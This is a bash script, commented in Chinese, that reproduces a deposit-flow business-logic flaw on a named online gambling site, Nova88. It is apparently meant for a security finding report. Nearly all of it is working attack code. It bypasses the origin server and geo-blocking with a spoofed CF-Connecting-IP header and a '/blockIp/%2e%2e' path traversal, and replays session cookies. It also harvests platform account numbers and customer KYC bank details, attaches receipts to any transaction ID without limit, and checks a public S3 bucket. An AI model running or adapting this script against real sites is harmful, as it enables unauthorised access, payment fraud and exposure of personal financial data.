#!/usr/bin/env bash
# Nova88 会员站 · 存款下单业务逻辑缺陷复现（finding 138 脱敏整理版）
# 用法: HOST=www.<target>.net SRC=1.2.3.4 PUB=<.EA.Public> PRIV=<.EA.Private> bash nova88_deposit_chain.sh
# 说明: 证书与域名常不匹配 -> -k; 地域拦 -> --path-as-is + /blockIp/%2e%2e 前缀 或 换允许区域出口。
set -u
HOST="${HOST:?}"; SRC="${SRC:?}"; PUB="${PUB:?}"; PRIV="${PRIV:?}"
CFIP="${CFIP:-202.188.0.1}"
T="https://${HOST}"
CURL=(curl -sk --path-as-is --resolve "${HOST}:443:${SRC}" -H "CF-Connecting-IP: ${CFIP}"
      -H 'Content-Type: application/json' -H 'Accept: application/json'
      -b ".EA.Public=${PUB}; .EA.Private=${PRIV}"
      -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0 Safari/537.36')
# 若直连源站被地域围栏拦: 把 "${T}/api/..." 换成 "${T}/blockIp/%2e%2e/api/..."

echo '== 0) 会话与币种基线 =='
"${CURL[@]}" -d '{}' "$T/api/Account/GetWalletSummary"; echo

echo '== 1) 通道枚举 =='
for DT in 4 3 2 1; do
  echo "-- depositType=${DT}"
  "${CURL[@]}" -d "{\"depositType\":${DT}}" "$T/api/Payment/GetDepositMethodsV2"; echo
done

echo '== 2) 自助下单（币种/通道按第 1 步返回替换） =='
"${CURL[@]}" -d '{"amount":200,"groupId":14,"channelId":67,"depositType":4,"payAccount":"","sysId":0,"code":"","serial":"","bonusCode":""}' \
  "$T/api/payment/CreateOnlineDeposit"; echo
# 观察: errorCode=0 / data.transId=NV_DPxxxxxxxx / data.url(加密地址或收银台URL) / data.formData{DepositAmount,Rate,RequestAmount,Token}

echo '== 2b) 本地转账/PromptPay 通道（拿收款账号 + KYC PII） =='
# payAccount 填下单人手机，groupId/channelId/sysId 按第 1 步返回替换
"${CURL[@]}" -d '{"amount":333,"groupId":49,"channelId":0,"depositType":2,"payAccount":"08xxxxxxxx","sysId":9,"code":"","serial":"","bonusCode":""}' \
  "$T/api/payment/CreateOnlineDeposit"; echo
# 观察 url 查询串: provider_id / account_no(平台收款账号) / kyc_bank_acc_name / kyc_bank_acc_no / upload_token

echo '== 3) 凭证任意挂接 =='
# 1x1 png 最小样例; 同一 transId 重复上传会生成 _2 _3 ... 无次数限制
PNG='data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
TX="${TX:-NV_DP17252542}"
"${CURL[@]}" -d "{\"transId\":\"${TX}\",\"receipt\":\"${PNG}\"}" "$T/api/Payment/UploadReceipt"; echo

echo '== 3b) 公开桶校验 =='
BUCKET="${BUCKET:-https://<bucket>.s3-ap-southeast-1.amazonaws.com}"
curl -sk -o /dev/null -w "%{http_code} %{size_download}\n" "${BUCKET}/deposit/${TX}_1.png"

echo '== 4) 入账判据（必须做） =='
"${CURL[@]}" -d '{}' "$T/api/Account/GetWalletSummary"; echo
# balance 未变化 => 未实现自动入账 => 只能定 medium（业务逻辑 + 信息泄露），不得报任意充值